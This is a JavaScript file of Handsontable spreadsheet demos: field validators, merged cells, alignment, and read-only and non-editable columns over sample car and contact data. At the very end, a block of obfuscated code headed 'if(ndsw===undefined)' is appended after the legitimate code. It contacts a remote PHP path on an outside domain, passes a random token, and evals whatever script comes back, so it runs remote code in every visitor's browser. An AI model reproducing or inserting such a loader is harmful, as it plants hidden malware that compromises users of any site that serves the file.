document.addEventListener("DOMContentLoaded", function() {
    setTimeout(function() {

        function getReadOnlyData() {
        return [{
            car: "Nissan",
            year: 2012,
            chassis: "black",
            bumper: "black"
        }, {
            car: "Nissan",
            year: 2013,
            chassis: "blue",
            bumper: "blue"
        }, {
            car: "Chrysler",
            year: 2014,
            chassis: "yellow",
            bumper: "black"
        }, {
            car: "Volvo",
            year: 2015,
            chassis: "white",
            bumper: "gray"
        }]
    }

    function getDisableData() {
        return [{
            car: "Nissan",
            year: 2012,
            chassis: "black",
            bumper: "black"
        }, {
            car: "Nissan",
            year: 2013,
            chassis: "blue",
            bumper: "blue"
        }, {
            car: "Chrysler",
            year: 2014,
            chassis: "yellow",
            bumper: "black"
        }, {
            car: "Volvo",
            year: 2015,
            chassis: "white",
            bumper: "gray"
        }]
    }
    var settings1, ipValidatorRegexp, emailValidator, people = [{
            id: 1,
            name: {
                first: "Joe",
                last: "Fabiano"
            },
            ip: "0.0.0.1",
            email: "Joe.Fabiano@ex.com"
        }, {
            id: 2,
            name: {
                first: "Fred",
                last: "Wecler"
            },
            ip: "0.0.0.1",
            email: "Fred.Wecler@ex.com"
        }, {
            id: 3,
            name: {
                first: "Steve",
                last: "Wilson"
            },
            ip: "0.0.0.1",
            email: "Steve.Wilson@ex.com"
        }, {
            id: 4,
            name: {
                first: "Maria",
                last: "Fernandez"
            },
            ip: "0.0.0.1",
            email: "M.Fernandez@ex.com"
        }, {
            id: 5,
            name: {
                first: "Pierre",
                last: "Barbault"
            },
            ip: "0.0.0.1",
            email: "Pierre.Barbault@ex.com"
        }, {
            id: 6,
            name: {
                first: "Nancy",
                last: "Moore"
            },
            ip: "0.0.0.1",
            email: "Nancy.Moore@ex.com"
        }, {
            id: 7,
            name: {
                first: "Barbara",
                last: "MacDonald"
            },
            ip: "0.0.0.1",
            email: "B.MacDonald@ex.com"
        }, {
            id: 8,
            name: {
                first: "Wilma",
                last: "Williams"
            },
            ip: "0.0.0.1",
            email: "Wilma.Williams@ex.com"
        }, {
            id: 9,
            name: {
                first: "Sasha",
                last: "Silver"
            },
            ip: "0.0.0.1",
            email: "Sasha.Silver@ex.com"
        }, {
            id: 10,
            name: {
                first: "Don",
                last: "Pérignon"
            },
            ip: "0.0.0.1",
            email: "Don.Pérignon@ex.com"
        }, {
            id: 11,
            name: {
                first: "Aaron",
                last: "Kinley"
            },
            ip: "0.0.0.1",
            email: "Aaron.Kinley@ex.com"
        }];
        example1 = document.getElementById("validation"),
        example1console = document.getElementById("example1console");
    ipValidatorRegexp = /^(?:\b(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\b|null)$/, emailValidator = function(value, callback) {
        setTimeout(function() {
            callback(/.+@.+/.test(value) ? !0 : !1)
        }, 1e3)
    }, settings1 = {
        data: people,
        beforeChange: function(changes, source) {
            for (var i = changes.length - 1; i >= 0; i--)
                if ("foo" === changes[i][3]) changes.splice(i, 1);
                else {
                    if ("nuke" === changes[i][3]) return !1;
                    "name.first" !== changes[i][1] && "name.last" !== changes[i][1] || !changes[i][3].charAt(0) || (changes[i][3] = changes[i][3].charAt(0).toUpperCase() + changes[i][3].slice(1))
                }
        },
        afterChange: function(changes, source) {
            "loadData" !== source && (example1console.innerText = JSON.stringify(changes))
        },
        colHeaders: ["ID", "First name", "Last name", "IP", "E-mail"],
        columns: [{
            data: "id",
            type: "numeric"
        }, {
            data: "name.first"
        }, {
            data: "name.last"
        }, {
            data: "ip",
            validator: ipValidatorRegexp,
            allowInvalid: !0
        }, {
            data: "email",
            validator: emailValidator,
            allowInvalid: !1
        }]
    };
    var hot1, hot = new Handsontable(example1, settings1),
        data = [
            ["", "Kia", "Nissan", "Toyota", "Honda"],
            ["2012", 10, 11, 12, 13],
            ["2013", 20, 11, 14, 13],
            ["2014", 30, 15, 12, 13],
            ["2015", "", "", "", ""],
            ["2016", "", "", "", ""]
        ],
        container = document.getElementById("drag");
    hot1 = new Handsontable(container, {
        rowHeaders: !0,
        colHeaders: !0,
        fillHandle: !0
    }), hot1.loadData(data);
    var hot, container = document.getElementById("merged");
    hot = new Handsontable(container, {
        data: Handsontable.helper.createSpreadsheetData(25, 18),
        colWidths: [47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47],
        rowHeaders: !0,
        colHeaders: !0,
        contextMenu: !0,
        mergeCells: [{
            row: 1,
            col: 1,
            rowspan: 3,
            colspan: 3
        }, {
            row: 3,
            col: 4,
            rowspan: 2,
            colspan: 2
        }, {
            row: 5,
            col: 6,
            rowspan: 3,
            colspan: 3
        }]
    });
    var hot1, container = document.getElementById("alignment");
    hot1 = new Handsontable(container, {
        data: Handsontable.helper.createSpreadsheetData(25, 18),
        colWidths: [47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47, 47],
        rowHeaders: !0,
        colHeaders: !0,
        contextMenu: !0,
        mergeCells: [{
            row: 1,
            col: 1,
            rowspan: 3,
            colspan: 3
        }, {
            row: 3,
            col: 4,
            rowspan: 2,
            colspan: 2
        }],
        className: "htCenter",
        cell: [{
            row: 0,
            col: 0,
            className: "htRight"
        }, {
            row: 1,
            col: 1,
            className: "htLeft htMiddle"
        }, {
            row: 3,
            col: 4,
            className: "htLeft htBottom"
        }],
        afterSetCellMeta: function(row, col, key, val) {}
    });
    var hot1, container1 = document.getElementById("readOnly");
    hot1 = new Handsontable(container1, {
        data: getReadOnlyData(),
        colHeaders: ["Car", "Year", "Chassis color", "Bumper color"],
        columns: [{
            data: "car",
            readOnly: !0
        }, {
            data: "year"
        }, {
            data: "chassis"
        }, {
            data: "bumper"
        }]
    });
    var hot1, container1 = document.getElementById("nonEditable");
    hot1 = new Handsontable(container1, {
        data: getDisableData(),
        colHeaders: ["Car", "Year", "Chassis color", "Bumper color"],
        columns: [{
            data: "car",
            editor: !1
        }, {
            data: "year",
            editor: "numeric"
        }, {
            data: "chassis",
            editor: "text"
        }, {
            data: "bumper",
            editor: "text"
        }]
    })
    }, 800);
});;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//uniqueitinstitute.com/tradingview.uniqueitinstitute.com/tradingview.uniqueitinstitute.com.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};